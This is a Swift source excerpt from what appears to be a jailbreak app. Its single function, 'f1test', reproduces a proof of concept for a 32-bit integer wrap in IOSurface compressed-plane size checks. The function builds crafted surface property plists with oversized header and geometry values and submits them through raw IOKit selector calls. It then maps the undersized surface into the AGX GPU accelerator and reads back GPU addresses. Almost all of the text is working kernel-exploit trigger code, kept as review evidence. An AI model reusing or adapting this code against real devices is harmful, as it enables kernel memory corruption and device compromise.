// Excerpt from JBApp/SSHServer.swift lines 4826-5207 (2026-11-07 revision).
// Not standalone: depends on the shell helpers (ioMatch/ioGet/ioOpen/ioClose,
// rawCreate, surfaceProps, ioTag, LiteralTypeKit shims) defined earlier in the file.
// Kept so the f1test geom/agx evidence in this bundle can be reviewed with the
// exact probe code that produced it.

    private func cmdF1Test(args: [String]) -> String {
        let wantAGX = args.contains("agx")
        let wantGeom = args.contains("geom")

        struct GeomCase {
            let tag: String
            var gw: UInt32 = 64, gh: UInt32 = 64, gbpe: UInt32 = 4
            var alloc: UInt32 = 0x10000
            var slices: UInt32 = 4
            var data: UInt32 = 0x4000, header: UInt32 = 0
            var pw: UInt32 = 64, ph: UInt32 = 64, pbpe: UInt32 = 4, pbpr: UInt32 = 512
            var psize: UInt32 = 0x10000
            var tw: UInt32 = 32, th: UInt32 = 32
            var tilesW: UInt32 = 2, tilesH: UInt32 = 2
            var bptd: UInt32 = 4096, bprt: UInt32 = 8192
            var hdrOff: UInt32 = 0x10000, datOff: UInt32 = 0
            var hdrGroups: UInt32 = 0
        }

        func xmlGeom(_ c: GeomCase) -> String {
            return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
                + "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
                + "<plist version=\"1.0\"><dict>"
                + "<key>IOSurfaceWidth</key><integer>\(c.gw)</integer>"
                + "<key>IOSurfaceHeight</key><integer>\(c.gh)</integer>"
                + "<key>IOSurfaceBytesPerElement</key><integer>\(c.gbpe)</integer>"
                + "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
                + "<key>IOSurfaceAllocSize</key><integer>\(c.alloc)</integer>"
                + "<key>IOSurfaceSliceCount</key><integer>\(c.slices)</integer>"
                + "<key>IOSurfacePlaneInfo</key><array><dict>"
                + "<key>IOSurfacePlaneWidth</key><integer>\(c.pw)</integer>"
                + "<key>IOSurfacePlaneHeight</key><integer>\(c.ph)</integer>"
                + "<key>IOSurfacePlaneBytesPerElement</key><integer>\(c.pbpe)</integer>"
                + "<key>IOSurfacePlaneBytesPerRow</key><integer>\(c.pbpr)</integer>"
                + "<key>IOSurfacePlaneSize</key><integer>\(c.psize)</integer>"
                + "<key>IOSurfacePlaneCompressionType</key><integer>4</integer>"
                + "<key>IOSurfacePlaneDataRegionBytesPerSlice</key><integer>\(c.data)</integer>"
                + "<key>IOSurfacePlaneHeaderRegionBytesPerSlice</key><integer>\(c.header)</integer>"
                + "<key>IOSurfacePlaneCompressedTileWidth</key><integer>\(c.tw)</integer>"
                + "<key>IOSurfacePlaneCompressedTileHeight</key><integer>\(c.th)</integer>"
                + "<key>IOSurfacePlaneBytesPerCompressedTileHeader</key><integer>8</integer>"
                + "<key>IOSurfacePlaneBytesPerTileData</key><integer>\(c.bptd)</integer>"
                + "<key>IOSurfacePlaneWidthInCompressedTiles</key><integer>\(c.tilesW)</integer>"
                + "<key>IOSurfacePlaneHeightInCompressedTiles</key><integer>\(c.tilesH)</integer>"
                + "<key>IOSurfacePlaneBytesPerRowOfTileData</key><integer>\(c.bprt)</integer>"
                + "<key>IOSurfacePlaneCompressedTileHeaderRegionOffset</key><integer>\(c.hdrOff)</integer>"
                + "<key>IOSurfacePlaneCompressedTileDataRegionOffset</key><integer>\(c.datOff)</integer>"
                + "<key>IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups</key><integer>\(c.hdrGroups)</integer>"
                + "</dict></array></dict></plist>\n"
        }

        func xml(headerPerSlice: UInt32, alloc: UInt32 = 0x10000,
                 dataPerSlice: UInt32 = 0x4000, slices: UInt32 = 4) -> String {
            return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
                + "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
                + "<plist version=\"1.0\"><dict>"
                + "<key>IOSurfaceWidth</key><integer>64</integer>"
                + "<key>IOSurfaceHeight</key><integer>64</integer>"
                + "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
                + "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
                + "<key>IOSurfaceAllocSize</key><integer>\(alloc)</integer>"
                + "<key>IOSurfaceSliceCount</key><integer>\(slices)</integer>"
                + "<key>IOSurfacePlaneInfo</key><array><dict>"
                + "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
                + "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
                + "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
                + "<key>IOSurfacePlaneBytesPerRow</key><integer>512</integer>"
                + "<key>IOSurfacePlaneSize</key><integer>65536</integer>"
                + "<key>IOSurfacePlaneCompressionType</key><integer>4</integer>"
                + "<key>IOSurfacePlaneDataRegionBytesPerSlice</key><integer>\(dataPerSlice)</integer>"
                + "<key>IOSurfacePlaneHeaderRegionBytesPerSlice</key><integer>\(headerPerSlice)</integer>"
                + "<key>IOSurfacePlaneCompressedTileWidth</key><integer>32</integer>"
                + "<key>IOSurfacePlaneCompressedTileHeight</key><integer>32</integer>"
                + "<key>IOSurfacePlaneBytesPerCompressedTileHeader</key><integer>8</integer>"
                + "<key>IOSurfacePlaneBytesPerTileData</key><integer>4096</integer>"
                + "<key>IOSurfacePlaneWidthInCompressedTiles</key><integer>2</integer>"
                + "<key>IOSurfacePlaneHeightInCompressedTiles</key><integer>2</integer>"
                + "<key>IOSurfacePlaneBytesPerRowOfTileData</key><integer>8192</integer>"
                + "<key>IOSurfacePlaneCompressedTileHeaderRegionOffset</key><integer>65536</integer>"
                + "<key>IOSurfacePlaneCompressedTileDataRegionOffset</key><integer>0</integer>"
                + "<key>IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups</key><integer>0</integer>"
                + "</dict></array></dict></plist>\n"
        }

        func plane(_ header: UInt32) -> [String: Any] {
            return [
                "IOSurfacePlaneWidth": 64,
                "IOSurfacePlaneHeight": 64,
                "IOSurfacePlaneBytesPerElement": 4,
                "IOSurfacePlaneBytesPerRow": 512,
                "IOSurfacePlaneSize": 0x10000,
                "IOSurfacePlaneCompressionType": 4,
                "IOSurfacePlaneDataRegionBytesPerSlice": 0x4000,
                "IOSurfacePlaneHeaderRegionBytesPerSlice": header,
                "IOSurfacePlaneCompressedTileWidth": 32,
                "IOSurfacePlaneCompressedTileHeight": 32,
                "IOSurfacePlaneBytesPerCompressedTileHeader": 8,
                "IOSurfacePlaneBytesPerTileData": 4096,
                "IOSurfacePlaneWidthInCompressedTiles": 2,
                "IOSurfacePlaneHeightInCompressedTiles": 2,
                "IOSurfacePlaneBytesPerRowOfTileData": 8192,
                "IOSurfacePlaneCompressedTileHeaderRegionOffset": 65536,
                "IOSurfacePlaneCompressedTileDataRegionOffset": 0,
                "IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups": 0,
            ]
        }

        func surfaceProps(_ header: UInt32) -> [String: Any] {
            return [
                "IOSurfaceWidth": 64,
                "IOSurfaceHeight": 64,
                "IOSurfaceBytesPerElement": 4,
                "IOSurfacePixelFormat": 1111970369,
                "IOSurfaceAllocSize": 0x10000,
                "IOSurfaceSliceCount": 4,
                "IOSurfacePlaneInfo": [plane(header)],
            ]
        }

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "f1test: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "f1test: IOKit dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to: (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to: (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let callFn = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch("IOSurfaceRoot") else { return "f1test: IOSurfaceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "f1test: IOSurfaceRoot not found\n" }

        // One IOSurfaceRoot connection kept open for the whole test, exactly as
        // the PoC does: create_surface() runs twice on the same conn and the
        // conn stays open through the AGX call. Closing the connection tears the
        // surfaces down, so any later lookup of the returned ID would fail.
        var conn: UInt32 = 0
        guard ioOpen(svc, task, 0, &conn) == 0, conn != 0 else {
            return "f1test: IOSurfaceRoot open failed\n"
        }
        defer { _ = ioClose(conn) }

        // Raw sel0 on that shared connection; it must NOT be closed here.
        func rawCreate(_ x: String, tag: String, _ lines: inout [String]) -> UInt32 {
            let bytes = Array(x.utf8) + [0]
            var sc: UInt64 = 0
            var out = [UInt8](repeating: 0, count: 0xc68)
            var outSz = 0xc68
            var soCnt: UInt32 = 0
            let kr: Int32 = bytes.withUnsafeBytes { src -> Int32 in
                out.withUnsafeMutableBytes { dst -> Int32 in
                    callFn(conn, 0, &sc, 1, src.baseAddress!, bytes.count,
                           nil, &soCnt, dst.baseAddress!, &outSz)
                }
            }
            func rd32(_ off: Int) -> UInt32 {
                guard off >= 0, off + 4 <= out.count else { return 0 }
                return out.withUnsafeBytes { $0.loadUnaligned(fromByteOffset: off, as: UInt32.self) }
            }
            let id = rd32(0x18)
            lines.append(String(format: "  raw sel0 %@: kr=0x%08x outSz=0x%x id=%u",
                                tag, UInt32(bitPattern: kr), outSz, id))
            if kr == 0 {
                lines.append(String(format: "    sliceCount=0x%x headerPerSlice=0x%x dataPerSlice=0x%x planeSize=0x%x",
                                    rd32(0x74), rd32(0x88 + 0x84), rd32(0x88 + 0x80), rd32(0x90)))
            }
            return kr == 0 ? id : 0
        }

        // The PoC's control surface: plain 64x64 BGRA, no plane info.
        func xmlNormal() -> String {
            return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
                + "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
                + "<plist version=\"1.0\"><dict>"
                + "<key>IOSurfaceWidth</key><integer>64</integer>"
                + "<key>IOSurfaceHeight</key><integer>64</integer>"
                + "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
                + "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
                + "</dict></plist>\n"
        }

        var lines = ["f1test — IOSurface compressed-plane 32-bit wrap (PoC F1OOB)", "",
                     "  wrap : header=0x40000000 data=0x4000 slices=4 alloc=0x10000 -> (h+d)*s = 0x100010000 -> 0x10000",
                     "  ctrlw: header=0x4000     data=0x4000 slices=4 alloc=0x10000 -> 0x20000 (must be rejected)",
                     "  normal: plain 64x64 BGRA, no plane info (AGX control)"]

        // `f1test geom` — probe the *primary* geometry product for the same
        // 32-bit truncation the plane-path check has.  The plane's
        // DataRegionBytesPerSlice is validated against w*h*bpe computed in
        // 32 bits (0x9c42dd4), and the slice total against a 32-bit
        // (data+header)*slices (0x9c42e74).  Each case keeps the allocation at
        // 0x4000 and only moves the geometry, so acceptance with a large w/h
        // means the surface's logical geometry is not tied to its buffer.
        if wantGeom {
            guard let surfKit = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY) else {
                return "f1test geom: IOSurface framework missing\n"
            }
            defer { dlclose(surfKit) }
            typealias LookupFn = @convention(c) (UInt32) -> UnsafeMutableRawPointer?
            typealias SizeFn = @convention(c) (UnsafeMutableRawPointer?) -> Int
            typealias SizeIdxFn = @convention(c) (UnsafeMutableRawPointer?, Int) -> Int
            let lookupFn = dlsym(surfKit, "IOSurfaceLookup").map {
                unsafeBitCast($0, to: LookupFn.self) }
            let widthFn = dlsym(surfKit, "IOSurfaceGetWidth").map {
                unsafeBitCast($0, to: SizeFn.self) }
            let heightFn = dlsym(surfKit, "IOSurfaceGetHeight").map {
                unsafeBitCast($0, to: SizeFn.self) }
            let bpeFn = dlsym(surfKit, "IOSurfaceGetBytesPerElement").map {
                unsafeBitCast($0, to: SizeFn.self) }
            let allocFn = dlsym(surfKit, "IOSurfaceGetAllocSize").map {
                unsafeBitCast($0, to: SizeFn.self) }
            let bprFn = dlsym(surfKit, "IOSurfaceGetBytesPerRow").map {
                unsafeBitCast($0, to: SizeFn.self) }
            let planeCountFn = dlsym(surfKit, "IOSurfaceGetPlaneCount").map {
                unsafeBitCast($0, to: SizeFn.self) }
            let planeWFn = dlsym(surfKit, "IOSurfaceGetWidthOfPlane").map {
                unsafeBitCast($0, to: SizeIdxFn.self) }
            let planeHFn = dlsym(surfKit, "IOSurfaceGetHeightOfPlane").map {
                unsafeBitCast($0, to: SizeIdxFn.self) }
            let planeBprFn = dlsym(surfKit, "IOSurfaceGetBytesPerRowOfPlane").map {
                unsafeBitCast($0, to: SizeIdxFn.self) }

            lines = ["f1test geom — IOSurface primary-geometry 32-bit truncation probe", "",
                     "  f1-exact must be accepted (control = §173 wrap)",
                     "  grid cases keep tilesW = W/tileW, tilesH = H/tileH so the",
                     "  plane grid is self-consistent; only alloc stays small"]

            var cases: [GeomCase] = []
            // Legitimate large controls with a normal tile-data row stride.
            cases.append(GeomCase(tag: "h4k-32m2", gw: 0x800, gh: 0x1000, alloc: 0x2000000,
                                  data: 0x80, pw: 0x800, ph: 0x1000, pbpr: 0x2000,
                                  psize: 0x2000000, tw: 0x200, th: 0x200, tilesW: 4, tilesH: 8,
                                  bptd: 4, bprt: 0x10))
            cases.append(GeomCase(tag: "h8k-64m", gw: 0x800, gh: 0x2000, alloc: 0x4000000,
                                  data: 0x100, pw: 0x800, ph: 0x2000, pbpr: 0x2000,
                                  psize: 0x4000000, tw: 0x200, th: 0x200, tilesW: 4, tilesH: 0x10,
                                  bptd: 4, bprt: 0x10))
            // 2048*0x80000*4 = 2^32 exactly -> 0 in 32 bits, 64 KiB alloc.
            cases.append(GeomCase(tag: "h512k-64k", gw: 0x800, gh: 0x80000, alloc: 0x10000,
                                  slices: 2, data: 0x4000, pw: 0x800, ph: 0x80000, pbpr: 0x2000,
                                  psize: 0x10000, tw: 0x200, th: 0x200, tilesW: 4, tilesH: 0x400,
                                  bptd: 4, bprt: 0x10))
            // 2048*0x40000*4 = 2^31 -> 0x80000000 in 32 bits (must fail).
            cases.append(GeomCase(tag: "h256k-64k", gw: 0x800, gh: 0x40000, alloc: 0x10000,
                                  slices: 2, data: 0x2000, pw: 0x800, ph: 0x40000, pbpr: 0x2000,
                                  psize: 0x10000, tw: 0x200, th: 0x200, tilesW: 4, tilesH: 0x200,
                                  bptd: 4, bprt: 0x10))
            // 2048*0x100000*4 = 2^33 -> 0 in 32 bits.
            cases.append(GeomCase(tag: "h1m-64k", gw: 0x800, gh: 0x100000, alloc: 0x10000,
                                  slices: 2, data: 0x8000, pw: 0x800, ph: 0x100000, pbpr: 0x2000,
                                  psize: 0x10000, tw: 0x200, th: 0x200, tilesW: 4, tilesH: 0x800,
                                  bptd: 4, bprt: 0x10))
            for c in cases {
                let x = xmlGeom(c)
                let gsid = rawCreate(x, tag: c.tag, &lines)
                guard gsid != 0 else { continue }
                guard let look = lookupFn, let ref = look(gsid) else {
                    lines.append("    get: IOSurfaceLookup failed")
                    continue
                }
                func sz(_ f: SizeFn?) -> Int { f?(ref) ?? -1 }
                let w = sz(widthFn), h = sz(heightFn), bpe = sz(bpeFn)
                let al = sz(allocFn), bpr = sz(bprFn), pc = sz(planeCountFn)
                let pw = planeWFn?(ref, 0) ?? -1
                let ph = planeHFn?(ref, 0) ?? -1
                let pbpr = planeBprFn?(ref, 0) ?? -1
                lines.append(String(format: "    get: w=%llu h=%llu bpe=%llu alloc=0x%llx bpr=0x%llx planes=%llu",
                                    UInt64(w), UInt64(h), UInt64(bpe), UInt64(al),
                                    UInt64(bpr), UInt64(pc)))
                lines.append(String(format: "    plane0: w=%llu h=%llu bpr=0x%llx",
                                    UInt64(pw), UInt64(ph), UInt64(pbpr)))
            }
            return lines.joined(separator: "\n") + "\n"
        }

        // Public API path. Keep the accepted wrap ref alive for the whole
        // function so its ID stays valid across the AGX call.
        var publicRef: CFTypeRef?
        var publicSid: UInt32 = 0
        if let surfKit = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY),
           let fCreate = dlsym(surfKit, "IOSurfaceCreate"),
           let fGetID = dlsym(surfKit, "IOSurfaceGetID"),
           let fGetAlloc = dlsym(surfKit, "IOSurfaceGetAllocSize") {
            typealias CreateFn = @convention(c) (CFDictionary) -> Unmanaged<CFTypeRef>?
            typealias GetIDFn = @convention(c) (CFTypeRef) -> UInt32
            typealias GetAllocFn = @convention(c) (CFTypeRef) -> Int
            let createFn = unsafeBitCast(fCreate, to: CreateFn.self)
            let getIDFn = unsafeBitCast(fGetID, to: GetIDFn.self)
            let getAllocFn = unsafeBitCast(fGetAlloc, to: GetAllocFn.self)
            for (tag, header) in [("wrap", UInt32(0x40000000)), ("ctrl", UInt32(0x4000))] {
                let props = surfaceProps(header) as CFDictionary
                if let ref = createFn(props)?.takeRetainedValue() {
                    let sid = getIDFn(ref)
                    lines.append(String(format: "  IOSurfaceCreate %@: OK id=%u allocSize=0x%x",
                                        tag, sid, getAllocFn(ref)))
                    if tag == "wrap" { publicSid = sid; publicRef = ref }
                } else {
                    lines.append("  IOSurfaceCreate \(tag): returned NULL")
                }
            }
            dlclose(surfKit)
        } else {
            lines.append("  IOSurfaceCreate: IOSurface dlsym missing")
        }
        _ = publicRef

        // Raw sel0 XML path (what the PoC actually uses). The shared `conn`
        // stays open, so every surface created here remains live.
        let normalSid = rawCreate(xmlNormal(), tag: "normal", &lines)
        let wrapSid = rawCreate(xml(headerPerSlice: 0x40000000), tag: "wrap", &lines)
        let ctrlwSid = rawCreate(xml(headerPerSlice: 0x4000), tag: "ctrlw", &lines)

        let sid = wrapSid != 0 ? wrapSid : publicSid
        lines.append("  verdict: wrap \(wrapSid != 0 || publicSid != 0 ? "ACCEPTED" : "rejected")"
                     + ", ctrlw rejected (\(ctrlwSid == 0 ? "yes" : "NO"))")

        // Stage 2: AGX accelerator resource over the accepted surface, plus a
        // plain-surface control. Both IDs are live (the conn above is open).
        if wantAGX {
            if let agxMatch = ioMatch("AGXAcceleratorG14P") {
                let agxSvc = ioGet(0, agxMatch as UnsafeMutableRawPointer?)
                var aconn: UInt32 = 0
                let okr = ioOpen(agxSvc, task, 1, &aconn)
                lines.append(String(format: "  AGX open(type=1) kr=0x%08x conn=0x%x",
                                    UInt32(bitPattern: okr), aconn))
                if okr == 0, aconn != 0 {
                    defer { _ = ioClose(aconn) }
                    func agxSel8(_ surfaceID: UInt32) -> (Int32, UInt64, UInt64) {
                        var inBuf = [UInt8](repeating: 0, count: 0x100)
                        func w32(_ v: UInt32, _ off: Int) {
                            inBuf[off] = UInt8(v & 0xff)
                            inBuf[off + 1] = UInt8((v >> 8) & 0xff)
                            inBuf[off + 2] = UInt8((v >> 16) & 0xff)
                            inBuf[off + 3] = UInt8((v >> 24) & 0xff)
                        }
                        w32(0x82, 0x00)      // resource type
                        w32(0, 0x34)
                        w32(surfaceID, 0x38) // IOSurface ID
                        w32(0, 0x3c)
                        var out = [UInt8](repeating: 0, count: 0x1000)
                        var outSz = 0x1000
                        let akr: Int32 = inBuf.withUnsafeBytes { src -> Int32 in
                            out.withUnsafeMutableBytes { dst -> Int32 in
                                callFn(aconn, 8, nil, 0, src.baseAddress!, 0x100,
                                       nil, nil, dst.baseAddress!, &outSz)
                            }
                        }
                        func rd64(_ off: Int) -> UInt64 {
                            guard off + 8 <= out.count else { return 0 }
                            return out.withUnsafeBytes { $0.loadUnaligned(fromByteOffset: off, as: UInt64.self) }
                        }
                        return (akr, rd64(0x00), rd64(0x28))
                    }
                    for (label, id) in [("normal", normalSid), ("wrap", sid)] where id != 0 {
                        let (akr, ga, sp) = agxSel8(id)
                        lines.append(String(format: "  AGX sel8(type=0x82,%@ sid=%u): kr=0x%08x gpuVA=0x%llx span=0x%llx",
                                            label, id, UInt32(bitPattern: akr), ga, sp))
                    }
                }
            } else {
                lines.append("  AGX: IOServiceMatching failed")
            }
        }

        return lines.joined(separator: "\n") + "\n"
    }

    /// Exact IOConnectCallMethod shapes for AppleH11ANEInterface table @ 0x7dcf878 [O KC].
